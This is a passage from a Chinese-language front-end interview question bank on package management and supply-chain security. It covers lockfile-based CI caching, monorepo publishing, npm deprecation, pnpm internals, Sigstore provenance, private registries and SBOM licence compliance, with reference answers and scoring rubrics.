      - run: pnpm install --frozen-lockfile
      - run: pnpm run build
```

`actions/setup-node` 的 `cache: 'pnpm'` 会自动以 `pnpm-lock.yaml` 哈希为 key 缓存 `~/.pnpm-store`。

**自定义缓存 key 示例**：

```yaml
- uses: actions/cache@v3
  with:
    path: |
      ~/.npm
      node_modules
    key: $&#123;&#123; runner.os &#125;&#125;-node-$&#123;&#123; hashFiles('**/package-lock.json') &#125;&#125;
    restore-keys: |
      $&#123;&#123; runner.os &#125;&#125;-node-
```

### lockfile 的作用

1. **缓存 key**：lockfile 变化表示依赖改变，必须重建缓存。
2. **确定性安装**：`--frozen-lockfile` / `--immutable` 保证 CI 严格按 lockfile 安装，不自动升级。
3. **安全校验**：lockfile 中的 integrity 保证缓存 tarball 未被篡改。

### 缓存失效与安全更新

- **失效场景**：lockfile 变更、包管理器版本升级、registry 切换、Node 版本变化。
- **安全更新**：
  - 定期跑 `npm audit fix` 或 `pnpm update --interactive`，通过 PR 更新 lockfile。
  - 不允许 CI 自动修改 lockfile，避免隐式升级。
  - 对私有 registry 做缓存代理，避免公网下载失败。

### 最佳实践

1. 区分依赖缓存和构建产物缓存，避免 node_modules 过大导致缓存上传慢。
2. 对 Monorepo，可用 `turbo.json` / `nx.json` 的远程缓存进一步加速。
3. CI 中使用 `npm ci` / `pnpm install --frozen-lockfile` / `yarn install --immutable`。
4. 定期清理过期缓存，防止缓存无限增长。

**评分维度**：
- 能说明以 lockfile 为 key 的缓存设计（35%）
- 能写出 GitHub Actions 或类似 CI 配置（25%）
- 能解释 `--frozen-lockfile` 的作用（20%）
- 能提到缓存失效和安全更新策略（20%）

**常见错误**：
- 以 `package.json` 而不是 lockfile 作为缓存 key，导致缓存频繁失效或过期。
- CI 中使用 `npm install` 而非 `npm ci`，导致 lockfile 被修改。
- 缓存整个 `node_modules` 而不清理，体积越来越大。

**延伸追问**：
- 如果 lockfile 没变但安装失败，可能是哪些原因？
- Monorepo 中多个子包的 lockfile 如何设计缓存 key？

**相关题目**：
- [FB-23-CO-B-004 什么是 lockfile](#FB-23-CO-B-004)
- [FB-23-CO-A-012 lockfile 安全与完整性校验](#FB-23-CO-A-012)

**参考资源**：
- [GitHub Actions - Caching dependencies](https://docs.github.com/en/actions/using-workflows/caching-dependencies-to-speed-up-workflows)
- [pnpm - Continuous Integration](https://pnpm.io/continuous-integration)

**口头回答版**：
> CI 里缓存依赖通常是把包管理器的缓存目录作为 cache，key 用 lockfile 的哈希。这样 lockfile 没变就可以复用缓存，lockfile 变了就重新下载。CI 安装时要用 frozen-lockfile，严格按 lockfile 装，不自动升级。比如 GitHub Actions 里 setup-node 支持 cache: 'pnpm'。要注意不要以 package.json 做 key，因为 package.json 没改 lockfile 也可能变；也不要在 CI 里用 npm install，会把 lockfile 改掉。安全更新要走 PR，定期 audit fix。


---

<a id="FB-23-SD-A-002"></a>
### FB-23-SD-A-002：设计 React 组件库的按需加载与产物方案

**题型**：系统设计题
**难度**：🟡 进阶
**岗位层级**：高级
**面试知识域**：23 包管理与供应链安全
**标签**：组件库、按需加载、sideEffects、peerDependencies、样式隔离
**出现频率**：高频
**预计回答时长**：15-20 分钟

**题目描述**：
设计一个 React 组件库（50+ 组件）的发布产物方案，要求：业务方按需加载（未用到的组件不进 bundle）、样式不污染宿主项目、支持主题定制、宿主项目的 React 版本不与组件库冲突。

**参考答案**：

1. **产物结构——组件粒度**：每个组件一个目录，ESM 保留模块拆分：

```text
dist/
  es/
    button/index.js
    button/style/index.js
    table/index.js
  lib/            # CJS 镜像
```

入口 `es/index.js` 只做全量 re-export；`sideEffects` 配置为 `["*.css", "*/style/*"]`，**显式标记样式文件有副作用**，其余模块允许摇树，未引用组件的 JS 被安全剔除。

2. **React 依赖隔离**：`react`、`react-dom` 声明为 `peerDependencies`（范围放宽到 `>=16.8` 或 `^17 || ^18`），绝不进 `dependencies`——否则宿主项目会装出两份 React，hooks 直接报 "Invalid hook call"。

3. **样式方案**：CSS-in-JS（编译期提取）或 CSS Modules + 统一类名前缀（`.cu-button`）；主题用 **CSS 变量**承载，宿主覆盖 `:root` 变量即换肤，无需重新编译组件库；避免全局标签选择器和无作用域类名。

4. **兼容老环境**：对不支持 tree-shaking 的消费方，提供 `babel-plugin-import` 类插件或文档指引按子路径引入（`@company/ui/es/button`）。

5. **类型与周边**：d.ts 随组件目录分发，props 类型单独导出；每个组件入口附带 `style` 子路径，支持"JS 按需、CSS 全量引入"与"JS+CSS 都按需"两种模式。

**评分维度**：
- 组件粒度产物 + sideEffects 精细配置（30%）
- peerDependencies 隔离宿主 React（25%）
- 样式隔离与 CSS 变量主题方案（25%）
- 老环境按需加载的兼容手段（10%）
- 类型分发（10%）

**常见错误**：
- 把 `react` 写进 `dependencies`，宿主项目 node_modules 里出现两份 React，一渲染就报 "Invalid hook call"，排查半天才发现是依赖分身。
- 图省事配 `sideEffects: false` 一刀切，组件的 CSS 文件被当成无副作用模块摇掉，页面所有样式丢失。
- 组件样式用全局类名（`.button`、`.title`）且无前缀，和宿主项目的样式互相覆盖，谁后加载谁生效。

**延伸追问**：
- 如果候选人答对了，可追问：CSS-in-JS 运行时方案对宿主性能有什么影响？编译期提取（如 vanilla-extract）解决了什么？
- 如果候选人答错了，可引导：`sideEffects` 配错时，为什么本地开发样式正常、生产构建样式全丢（开发模式不做 tree-shaking）？

**相关题目**：
- [FB-23-SD-A-001 在组件库/插件平台中，如何设计 peerDependencies 机制以避免多版本 React/Vue 冲突](#FB-23-SD-A-001)
- [FB-23-CO-A-015 tree-shaking 是什么？sideEffects 字段如何影响它](#FB-23-CO-A-015)

**参考资源**：
- [webpack - tree shaking / sideEffects](https://webpack.js.org/guides/tree-shaking/)
- [npm Docs - peerDependencies](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#peerdependencies)

**口头回答版**：
> 产物按组件拆目录，ESM 保留模块粒度，sideEffects 里显式把 CSS 和 style 目录标为有副作用，其余模块才能安全摇树，实现按需加载。react 和 react-dom 必须放 peerDependencies，进 dependencies 会让宿主装出两份 React，hooks 直接炸。样式用 CSS Modules 加统一前缀做隔离，主题用 CSS 变量，宿主覆盖变量就换肤。老环境提供 babel-plugin-import 或子路径引入做兜底。常见的坑是 sideEffects 一刀切把 CSS 摇掉，还有全局无前缀类名污染宿主。
---

<a id="FB-23-SD-A-003"></a>
### FB-23-SD-A-003：设计 pnpm Monorepo 多包的版本联动与发布编排方案

**题型**：系统设计题
**难度**：🟡 进阶
**岗位层级**：高级
**面试知识域**：23 包管理与供应链安全
**标签**：monorepo、pnpm workspace、changesets、拓扑排序、发布编排
**出现频率**：高频
**预计回答时长**：15-20 分钟

**题目描述**：
pnpm monorepo 内有 10 个包：`utils → hooks → components → app` 形成依赖链，另有若干独立工具包。请设计版本策略与发布编排：哪些包独立版本、哪些联动、如何只发布变更的包、发布顺序如何保证安全。

**参考答案**：

1. **版本策略分层**：
   - 强耦合的套件包（`hooks`、`components` 等同节奏演进的）可用固定版本（fixed），一次发布同升版本。
   - 独立工具包用独立版本（independent），各自演进，避免改一个工具函数全库发版。
   - 包间依赖统一用 `workspace:*` / `workspace:^` 协议声明，本地开发始终解析到工作区源码，发布时由工具替换为真实版本号。

2. **变更检测与级联**：changesets 基于 git 差异收集每个变更包的 bump 级别声明；发布计算时自动**级联**——`utils` 升 patch，依赖它的 `hooks`、`components` 自动补 patch bump 并更新依赖范围，保证下游拿到修复。

3. **拓扑序发布**：按依赖图拓扑排序（utils → hooks → components），`pnpm -r publish` 天然按拓扑执行；应用层 `app` 不发布（只消费），用 `workspace:*` 引用。

4. **只发变更包**：`pnpm publish -r --filter` 配合 changesets 计算的变更集，跳过版本未变化的包；CI 中先 `changeset version` 生成版本 PR，合并后触发发布工作流。

5. **防错与恢复**：发布前按拓扑序全量构建验证（上游包先构建，下游引用其产物类型）；发布过程记录已完成清单，单包失败可从断点重试；registry 侧禁止同版本覆盖发布（`--no-git-checks` 之外的防护靠 CI 独占发布权限）。

**评分维度**：
- 固定/独立版本的选型依据（25%）
- workspace 协议与发布时版本替换（25%）
- 级联 bump 与拓扑序发布（30%）
- 断点恢复与发布权限收敛（20%）

**常见错误**：
- 所有包强制统一版本号，改一行工具函数 10 个包全部发新版，下游项目每天被升级 PR 轰炸，最终没人敢升。
- 不按拓扑序发布：`components` 先发布且引用了 `utils` 尚未发布的新 API，用户安装后运行时直接报模块不存在。
- 本地联调靠手动 `npm link` 或写死 `file:../utils`，提交时忘记换回 `workspace:` 协议，发布后消费方解析到一个不存在的本地路径。

**延伸追问**：
- 如果候选人答对了，可追问：monorepo 里某个包要被外部项目单独使用，发布策略要做什么调整？
- 如果候选人答错了，可引导：changesets 级联 bump 时，如果 `utils` 升了 major，`components` 只声明 `workspace:^`，会发生什么？

**相关题目**：
- [FB-23-EN-A-011 Monorepo 中的 workspace 如何设计](#FB-23-EN-A-011)
- [FB-23-CO-A-019 什么是 npm 的 resolutions / overrides](#FB-23-CO-A-019)

**参考资源**：
- [pnpm - workspace 协议](https://pnpm.io/zh/workspaces)
- [changesets - 固定与独立版本](https://github.com/changesets/changesets/blob/main/docs/fixed-packages.md)

**口头回答版**：
> 版本策略分两层：同节奏演进的套件包用固定版本，独立工具包用独立版本，别改一行代码全库发版。包间依赖统一写 workspace 协议，本地解析到源码，发布时自动替换成真实版本号。变更用 changesets 收集，utils 升了版本会自动给依赖它的 hooks、components 级联补 bump。发布按依赖图拓扑排序，utils 先 components 后，CI 用 filter 只发变更的包。防错上发布权限收敛到 CI，全量构建先行，单包失败支持断点重试。最常见的坑是手动 npm link 联调完忘了换回 workspace 协议。
---

<a id="FB-23-SD-A-004"></a>
### FB-23-SD-A-004：设计内部 npm 包的弃用与平滑迁移方案

**题型**：系统设计题
**难度**：🟡 进阶
**岗位层级**：高级
**面试知识域**：23 包管理与供应链安全
**标签**：npm deprecate、codemod、依赖治理、迁移、ESLint
**出现频率**：中频
**预计回答时长**：15-20 分钟

**题目描述**：
公司内部的 `legacy-utils` 包要废弃，由新的 `@company/utils` 替代，目前 30+ 项目依赖它。请设计平滑弃用与迁移方案：如何通知使用方、如何降低迁移成本、如何防止新代码继续引用、如何确认迁移收尾。

**参考答案**：

1. **正式标记弃用**：对 `legacy-utils` 所有版本执行 `npm deprecate legacy-utils@'*' '迁移说明与新包链接'`，任何项目 install 时终端都会打印警告；包 README、内部文档站同步标注"已废弃 + 迁移指南"。

2. **提供兼容层降低门槛**：新包提供 `legacy` 兼容导出（对旧 API 做 re-export 或薄封装），项目第一步只需全局替换包名即可跑起来，之后再逐模块切换到新 API——把"一步到位"拆成两个低风险步骤。

3. **自动化迁移**：用 jscodeshift 写 codemod，批量替换 `import` 路径与签名变化不大的 API 调用；对无法自动迁移的 API 在 codemod 报告里列出清单，人工兜底。

4. **防止回流**：在所有项目共享的 ESLint 配置中加 `no-restricted-imports`，import `legacy-utils` 直接报错（存量文件可先设 warn 配豁免清单，限期清零）；CI 增加依赖扫描，新 PR 引入 legacy 包直接失败。

5. **推进与收尾**：按团队排期迁移，内部治理看板追踪各项目剩余引用数；引用清零后对 `legacy-utils` 最后一个版本保留 deprecate 状态——**不 unpublish、不删包**，老项目的 lockfile 仍需要它能被安装；源码仓库归档为只读，文档保留迁移说明。

**评分维度**：
- deprecate + 文档的正式通知机制（20%）
- 兼容层 + codemod 的低成本迁移路径（30%）
- ESLint/CI 防止新代码回流（25%）
- 收尾策略正确（不 unpublish，老 lockfile 可安装）（25%）

**常见错误**：
- 直接在私有 registry 删除或 unpublish 旧包，老项目任何一次全新 `install`（新同事入职、CI 缓存失效）都直接失败。
- 只发一封邮件/一条群消息通知，没有任何技术手段拦截，新项目继续引用 legacy 包，迁移永远收不了尾。
- 新旧包 API 差异大却不提供 codemod 和兼容层，30 个项目全靠人肉对照文档改，迁移周期拖到无限期。

**延伸追问**：
- 如果候选人答对了，可追问：如果有项目因为历史原因永远无法迁移，治理策略上怎么办（豁免清单 + 定期评审 + 冻结版本风险告知）？
- 如果候选人答错了，可引导：`npm deprecate` 和 `npm unpublish` 对下游已固化 lockfile 的项目分别有什么影响？

**相关题目**：
- [FB-23-CO-A-017 如何评估是否引入一个新的 npm 包](#FB-23-CO-A-017)
- [FB-23-CP-A-001 前端多团队如何建立依赖治理体系](#FB-23-CP-A-001)

**参考资源**：
- [npm Docs - npm deprecate](https://docs.npmjs.com/cli/v10/commands/npm-deprecate)
- [jscodeshift](https://github.com/facebook/jscodeshift)

**口头回答版**：
> 第一步正式标记：对所有版本 npm deprecate 并写明迁移指引，install 时每个项目都能看到警告。第二步降门槛：新包提供 legacy 兼容导出，项目先换包名跑起来，再逐步换新 API；签名变化不大的部分用 jscodeshift 写 codemod 自动改。第三步防回流：共享 ESLint 配置加 no-restricted-imports，CI 扫描新 PR 引入 legacy 包直接打回。最后治理看板追踪剩余引用，清零后保留 deprecate 状态但绝不 unpublish，因为老项目的 lockfile 还要能装。
---

## 深入题（7 道）{#proficient}

<a id="FB-23-FS-P-017"></a>
### FB-23-FS-P-017：pnpm 的 content-addressable store 与 hard link 机制是如何工作的？

**题型**：框架原理题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：pnpm、content-addressable-store、hard-link、依赖隔离
**出现频率**：中频
**预计回答时长**：8-15 分钟

**题目描述**：
请深入解释 pnpm 为什么能节省磁盘空间、避免幽灵依赖。它的全局 store、hard link 与符号链接机制分别是如何配合的？

**参考答案**：

pnpm 的核心设计是 **content-addressable store + hard link + 严格依赖树**。

### 全局 store

pnpm 把所有下载过的包按内容哈希存放到全局 store（默认 `~/.pnpm-store`）。每个包版本只保留一份真实文件，key 是 tarball 的内容哈希。

```text
~/.pnpm-store/
├── files/
│   └── xx/xxxxx...xxxx/  <-- 内容哈希目录，存真实文件
└── metadata/
    └── registry.npmjs.org/
        └── lodash/
            └── 4.17.21.json
```

### Hard link

安装时，pnpm 不会复制文件，而是在项目 `node_modules/.pnpm/{package}@{version}/node_modules/{package}` 创建指向全局 store 的 hard link。

- Hard link 不占用额外磁盘空间（同一份 inode）。
- 即使删除 store 中的某个入口，只要项目还在引用，文件内容就不会被释放。
- 不同项目、同一版本的包共享同一份物理文件。

### 符号链接（symlink）

项目顶层 `node_modules` 只展示直接依赖：

```text
node_modules/
├── A -> .pnpm/A@1.0.0/node_modules/A
└── B -> .pnpm/B@1.0.0/node_modules/B

.pnpm/
├── A@1.0.0/node_modules/A
│   └── node_modules/
│       └── C -> ../../C@1.0.0/node_modules/C
├── B@1.0.0/node_modules/B
│   └── node_modules/
│       └── C -> ../../C@1.0.0/node_modules/C
└── C@1.0.0/node_modules/C
```

- A 只能访问自己的依赖 C，不能访问 B 的依赖（除非 C 也是 A 的直接依赖）。
- 顶层代码只能 `import` 直接声明的依赖，杜绝幽灵依赖。

### 严格依赖树

每个包都有自己独立的 `node_modules`，包管理器按照 `package.json` 中声明的依赖关系精确创建链接。这与 npm/yarn Classic 的扁平化 hoisting 形成鲜明对比。

### 优势

1. **磁盘节省**：同版本全局只存一份。
2. **安装快速**：hard link 创建速度远快于复制或解压。
3. **无幽灵依赖**：顶层只有直接依赖。
4. **多版本共存**：不同版本在 `.pnpm` 中并列存在，互不影响。

### 兼容处理

部分工具（如 Jest、React Native）期望依赖被 hoisting 到顶层。pnpm 提供：

- `shamefully-hoist=true`：模拟 npm 的扁平化结构。
- `public-hoist-pattern[]=*eslint*`：把特定包提升到顶层。
- `.pnpmfile.cjs`：自定义依赖解析逻辑。

**评分维度**：
- 能解释 content-addressable store 的内容寻址思想（25%）
- 能说明 hard link 与 symlink 的分工（25%）
- 能画出/描述 pnpm 的 node_modules 结构（25%）
- 能分析严格依赖树如何避免幽灵依赖及兼容方案（25%）

**常见错误**：
- 认为 pnpm 只是把依赖压缩存一份。
- 混淆 hard link 和 symlink。
- 不知道 `shamefully-hoist` 的存在和用途。

**延伸追问**：
- 如果全局 store 损坏，pnpm 会怎么处理？
- pnpm 的 hard link 在 Windows 上有什么限制？

**相关题目**：
- [FB-23-CO-A-010 node_modules 结构差异](#FB-23-CO-A-010)
- [FB-23-CO-B-007 幽灵依赖](#FB-23-CO-B-007)

**参考资源**：
- [pnpm - How peers are resolved](https://pnpm.io/how-peers-are-resolved)
- [pnpm - Store](https://pnpm.io/cli/store)

**口头回答版**：
> pnpm 的核心是 content-addressable store 加 hard link 加严格依赖树。所有包按内容哈希存在一个全局 store 里，同一个版本只存一份。安装时通过 hard link 把文件挂到项目的 .pnpm 目录下，再通过软链接把直接依赖挂到 node_modules 顶层。这样每个包的依赖是隔离的，A 只能看到自己的依赖，顶层代码也只能 import 直接声明的包，彻底避免幽灵依赖。如果有些工具需要扁平化，可以开 shamefully-hoist。

---

<a id="FB-23-SE-P-018"></a>
### FB-23-SE-P-018：Sigstore、Provenance 与 NPM 发布签名是什么？它们如何提升供应链安全？

**题型**：安全题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：sigstore、provenance、npm-signatures、供应链安全、SLSA
**出现频率**：中频
**预计回答时长**：8-15 分钟

**题目描述**：
请介绍 Sigstore、npm provenance 与发布签名（publish signatures）的概念、工作原理，以及它们在前端供应链安全中的作用。

**参考答案**：

### 传统风险

过去 npm 包发布只需维护者账号密码或 token，攻击者盗取账号即可发布恶意版本，下游无法验证“这个包是否真的来自官方 CI”。

### npm Publish Signatures

npm 支持用**发布者私钥**对包进行签名。安装时可验证签名是否来自可信发布者。

```bash
npm audit signatures
```

npm 会检查 registry 返回的签名是否与包作者注册在 npm 的公钥匹配。

### Sigstore

Sigstore 是一个开源的工件签名与验证基础设施，由 Linux 基金会维护，包含：

- **Fulcio**：短期证书颁发机构（CA），基于 OIDC 身份（如 GitHub Actions、Google 账号）。
- **Rekor**：透明日志，记录所有签名事件，可审计。
- **Cosign**：签名与验证工具。

特点：

- 不需要长期维护 GPG 私钥，签名与 CI 身份绑定。
- 证书有效期短，降低私钥泄露风险。
- 所有签名事件上链，便于溯源。

### npm Provenance

npm Provenance 是 npm 与 Sigstore 合作的成果，用于证明某个包版本是在**特定的 GitHub Actions 工作流**中从**特定的 Git commit** 构建出来的。

```json
{
  "dist": {
    "attestations": {
      "provenance": {
        "url": "https://registry.npmjs.org/.../provenance"
      }
    }
  }
}
```

验证方式：

```bash
npm audit signatures
# 或在 npm 网站查看 "Provenance" 徽章
```

### 安全价值

1. **身份绑定**：包的来源不再是“某个账号”，而是“某次可信 CI 构建”。
2. **构建可追溯**：可验证构建时使用的源码 commit、工作流文件。
3. **降低账号泄露风险**：即使账号 token 泄露，无法在本地伪造 provenance。
4. **合规与审计**：满足 SLSA（Supply-chain Levels for Software Artifacts）等级要求。

### 落地建议

- 在 GitHub Actions 中启用 `npm publish --provenance`。
- CI 中运行 `npm audit signatures` 验证依赖 provenance。
- 对关键内部包也引入 Sigstore 签名或自研 provenance 机制。
- 结合 SBOM 记录构建所用依赖和来源。

**评分维度**：
- 能解释 Sigstore 三件套（Fulcio/Rekor/Cosign）的作用（30%）
- 能说明 npm provenance 与传统签名的区别（25%）
- 能描述 provenance 在 CI/CD 中的生成与验证流程（25%）
- 能分析对供应链安全的价值（20%）

**常见错误**：
- 把 provenance 等同于普通 HTTPS/TLS 安全传输。
- 认为 provenance 能防止所有恶意代码，忽略源码本身被污染的情况。
- 不知道 `npm audit signatures` 可以验证签名。

**延伸追问**：
- 如果攻击者入侵了 GitHub Actions 工作流，provenance 还有效吗？
- 企业内部如何自建类似 provenance 的可追溯体系？

**相关题目**：
- [FB-23-CO-A-012 lockfile 安全与完整性校验](#FB-23-CO-A-012)
- [FB-23-SD-R-030 构建产物 SBOM 与可追溯体系](#FB-23-SD-R-030)

**参考资源**：
- [npm Docs - Generating provenance statements](https://docs.npmjs.com/generating-provenance-statements)
- [Sigstore 官方网站](https://www.sigstore.dev/)
- [SLSA 规范](https://slsa.dev/)

**口头回答版**：
> Sigstore 是一套开源签名基础设施，包括 Fulcio 发短期证书、Rekor 记录透明日志、Cosign 做签名验证。npm Provenance 就是 npm 用 Sigstore 证明一个包是在哪个 GitHub Actions 工作流、哪个 commit 上构建出来的。这样包的来源不再是某个账号，而是可信 CI，能降低账号被盗发布恶意包的风险。验证可以用 npm audit signatures，npm 网站上也会有 Provenance 徽章。企业里对关键包也可以引入类似机制，结合 SBOM 做可追溯。

---

<a id="FB-23-CO-P-019"></a>
### FB-23-CO-P-019：什么是依赖地狱？如何解决版本冲突、循环依赖与依赖分身？

**题型**：概念题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：dependency-hell、版本冲突、circular-dependency、deduplication
**出现频率**：高频
**预计回答时长**：8-15 分钟

**题目描述**：
请解释“依赖地狱”的具体表现，分析版本冲突、循环依赖与依赖分身（dependency duplication）的产生原因，并给出系统性的解决方案。

**参考答案**：

### 依赖地狱的表现

1. **版本冲突**：不同依赖要求同一库的不同 major 版本，导致无法同时满足。
2. **依赖分身**：同一库多个版本被打包进产物，体积膨胀、状态分裂。
3. **循环依赖**：A 依赖 B，B 依赖 C，C 又依赖 A，导致解析异常或运行时错误。
4. **隐形依赖**：通过幽灵依赖隐式引用，维护困难。

### 版本冲突

示例：

```text
app
├── lib-a -> react@^17
└── lib-b -> react@^18
```

React 17 和 18 不能共存于同一应用，必须统一。

解决方案：

- **升级/降级依赖**：使所有依赖使用兼容版本。
- **覆盖版本**：

```json
{
  "overrides": {
    "react": "18.2.0"
  }
}
```

- **使用 resolutions**（yarn）：

```json
{
  "resolutions": {
    "react": "18.2.0"
  }
}
```

- **fork 或替换库**：如果某库长期不更新，考虑替换。

### 依赖分身

示例：

```text
app
├── lib-a -> lodash@4.17.15
└── lib-b -> lodash@4.17.21
```

两个版本兼容但都会被安装/打包。

解决方案：

- 统一版本范围，lockfile 会去重。
- 使用 `npm dedupe`、`pnpm dedupe`。
- 配置 `overrides` / `resolutions` 强制统一。
- 在 Monorepo 中用 `catalog:` 统一管理版本。

### 循环依赖

示例：

```js
// a.js
const b = require('./b');
module.exports = { a: 'A', b };

// b.js
const a = require('./a');
module.exports = { b: 'B', a };
```

Node.js 会返回未完成的 exports，可能拿到空对象或部分对象。

解决方案：

1. **重构代码**：把公共逻辑抽到第三个模块。
2. **延迟 require**：把 require 放到函数内部，避免顶层循环。
3. **ESM 的静态循环**：ESM 通过 TDZ（Temporal Dead Zone）处理循环引用，访问未完成初始化的绑定会报错。

### 系统性治理

- 建立依赖准入机制，新增依赖需审批。
- 定期跑 `npm outdated`、`pnpm outdated`。
- 使用 Dependabot/Renovate 自动提交升级 PR。
- 在 CI 中检测重复依赖（如 `bundlesize`、自定义脚本）。
- 对核心框架版本做组织级统一。

**评分维度**：
- 能解释依赖地狱的四种表现（25%）
- 能给出版本冲突和依赖分身的解决手段（30%）
- 能说明循环依赖的处理方式（25%）
- 能提出组织级治理策略（20%）

**常见错误**：
- 遇到冲突就用 `--force` 或 `--legacy-peer-deps` 绕过，不解决根本问题。
- 认为 lockfile 能自动解决所有版本冲突。
- 对循环依赖不做重构，只加延迟 require 掩盖问题。

**延伸追问**：
- `overrides` 和 `resolutions` 有什么区别？
- 如果 React 17 和 18 必须共存，微前端是不是唯一解？

**相关题目**：
- [FB-23-CO-A-009 依赖解析与 deduplication](#FB-23-CO-A-009)
- [FB-23-CA-P-022 依赖版本冲突分析](#FB-23-CA-P-022)

**参考资源**：
- [npm Docs - overrides](https://docs.npmjs.com/cli/v10/configuring-npm/package-json#overrides)
- [Node.js - Cycles](https://nodejs.org/api/modules.html#cycles)

**口头回答版**：
> 依赖地狱就是项目依赖关系复杂到难以维护的状态，常见表现有版本冲突、依赖分身、循环依赖、隐形依赖。版本冲突可以用 overrides 或 resolutions 强制统一版本；依赖分身要统一版本范围、跑 dedupe；循环依赖最好重构代码，把公共逻辑抽出来，或者延迟 require。组织层面要建立依赖审批、定期升级、自动 PR 和 CI 检测机制，不能光靠 lockfile。

---

<a id="FB-23-EN-P-020"></a>
### FB-23-EN-P-020：私有 Registry / Verdaccio 如何企业级部署？

**题型**：工程化题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：registry、verdaccio、私有仓库、npm-proxy、企业部署
**出现频率**：中频
**预计回答时长**：8-15 分钟

**题目描述**：
请设计一个企业级私有 npm registry 方案，包括 Verdaccio 部署、上游代理、权限控制、高可用与 CI 集成。

**参考答案**：

### 为什么需要私有 Registry

1. 发布内部私有包，不暴露到 npm 公共 registry。
2. 做上游 npm 的缓存代理，提升安装速度和稳定性。
3. 统一管控可安装包范围，防止 dependency confusion。
4. 审计和记录所有包下载行为。

### Verdaccio 部署

Verdaccio 是轻量级私有 npm registry，支持 uplink、auth、storage 插件。

基础配置（`config.yaml`）：

```yaml
storage: ./storage
auth:
  htpasswd:
    file: ./htpasswd
    max_users: 1000
uplinks:
  npmjs:
    url: https://registry.npmjs.org/
    max_fails: 3
    timeout: 30s
packages:
  '@company/*':
    access: $authenticated
    publish: $authenticated
    unpublish: admin
  '**':
    access: $all
    publish: $authenticated
    proxy: npmjs
middlewares:
  audit:
    enabled: true
logs:
  - { type: stdout, format: pretty, level: http }
```

### 权限控制

- **Scope 隔离**：内部包强制使用 `@company/` scope。
- **认证方式**：htpasswd、LDAP、GitHub OAuth、JWT。
- **发布权限**：普通开发者只读，CI/CD 账号可发布，管理员可 unpublish。
- **包白名单**：通过 Verdaccio 插件或反向代理限制可安装的公共包。

### 高可用

- **存储后端**：使用 S3/MinIO 替代本地文件存储，支持多实例共享。
- **负载均衡**：部署多个 Verdaccio 实例，前置 Nginx/HAProxy。
- **缓存预热**：CI 中常用包提前下载缓存。
- **备份策略**：定期备份 metadata 和 tarball。

### CI 集成

```bash
# .npmrc
@company:registry=https://registry.company.com/
registry=https://registry.company.com/
//registry.company.com/:_authToken=${NPM_TOKEN}
```

GitHub Actions 示例：

```yaml
- run: npm publish
  env:
    NODE_AUTH_TOKEN: $&#123;&#123; secrets.NPM_TOKEN &#125;&#125;
```

### 安全加固

1. 禁用公共 registry 直连，所有安装必须经过私有 registry。
2. 对上传的私有包做病毒扫描和源码审计。
3. 开启审计日志，记录 who/when/what。
4. 与内部 SSO 集成，定期轮换 publish token。
5. 防范 dependency confusion：私有 scope 与公共 scope 严格区分。

**评分维度**：
- 能说明私有 registry 的核心价值（20%）
- 能给出 Verdaccio 配置示例（25%）
- 能设计权限控制和高可用方案（25%）
- 能说明 CI 集成与安全加固措施（30%）

**常见错误**：
- 只部署单节点本地 Verdaccio，不做存储共享和高可用。
- 私有包不使用 scope，导致与公共包命名冲突。
- CI token 权限过大，普通开发者也能 publish。

**延伸追问**：
- 如果 Verdaccio 挂了，如何保证 CI 还能安装依赖？
- 如何防止内部开发者绕过私有 registry 直接装公共包？

**相关题目**：
- [FB-23-SE-A-013 供应链攻击常见手段](#FB-23-SE-A-013)
- [FB-23-SD-R-025 供应链安全防御体系](#FB-23-SD-R-025)

**参考资源**：
- [Verdaccio 官方文档](https://verdaccio.org/)
- [npm Docs - scopes](https://docs.npmjs.com/cli/v10/using-npm/scope)

**口头回答版**：
> 企业级私有 registry 主要用来发内部包、做 npm 缓存代理、统一管控安装范围。Verdaccio 是个轻量方案，配置里要设置 storage、auth、uplink 代理 npmjs、packages 权限。内部包最好用 @company/ scope 隔离，权限上分开发者只读、CI 可发布、管理员可删除。高可用上要用 S3 做共享存储、多实例加负载均衡。CI 里通过 .npmrc 配置 registry 和 auth token。安全上要禁用直连公共 registry、开启审计日志、定期轮换 token、防止 dependency confusion。

---

<a id="FB-23-SE-P-021"></a>
### FB-23-SE-P-021：SBOM 是什么？如何做许可证合规？

**题型**：安全题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：SBOM、license、许可证合规、软件物料清单
**出现频率**：中频
**预计回答时长**：8-15 分钟

**题目描述**：
请解释 SBOM（Software Bill of Materials）的概念、主流格式，以及前端项目如何进行许可证合规检查。

**参考答案**：

### SBOM 概念

SBOM 是软件物料清单，列出软件产品包含的所有组件、版本、来源、许可证、依赖关系。它类似硬件产品的 BOM 表，是供应链安全和合规审计的基础。

### 主流格式

1. **SPDX**（Software Package Data Exchange）：Linux 基金会主导，支持 tag-value、JSON、RDF、YAML。
2. **CycloneDX**：OWASP 主导，JSON/XML 格式，强调安全漏洞关联。
3. **SWID**（ISO/IEC 19770-2）：软件标识标签，常用于政府采购场景。

### 前端生成 SBOM

```bash
# npm
npm sbom --format=spdx-json --path=.

# cyclonedx-npm
npx @cyclonedx/cyclonedx-npm --output-file sbom.json

# pnpm
pnpm sbom --format=cyclonedx-json
```

示例输出（SPDX JSON 片段）：

```json
{
  "packages": [
    {
      "SPDXID": "SPDXRef-Package-lodash",
      "name": "lodash",
      "versionInfo": "4.17.21",
      "downloadLocation": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
      "licenseConcluded": "MIT"
    }
  ]
}
```

### 许可证合规

常见开源许可证风险：

| 类型 | 示例 | 商用风险 |
|------|------|---------|
| 宽松型 | MIT、Apache-2.0、BSD | 低，需保留版权声明 |
| Copyleft | GPL-2.0/3.0、AGPL | 高，可能要求开源衍生作品 |
| 弱 Copyleft | MPL-2.0、LGPL | 中，需按模块区分 |
| 特殊 | SSPL、Elastic-2.0 | 高，限制云服务使用 |

合规流程：

1. **扫描**：用 `license-checker`、`fossa`、`snyk`、`cyclonedx` 扫描所有依赖许可证。
2. **分类**：建立允许列表、拒绝列表、需审批列表。
3. **阻断**：CI 中拒绝高风险许可证进入产物。
4. **记录**：把 SBOM 随版本发布归档。
5. **审计**：定期复核新增依赖的许可证。

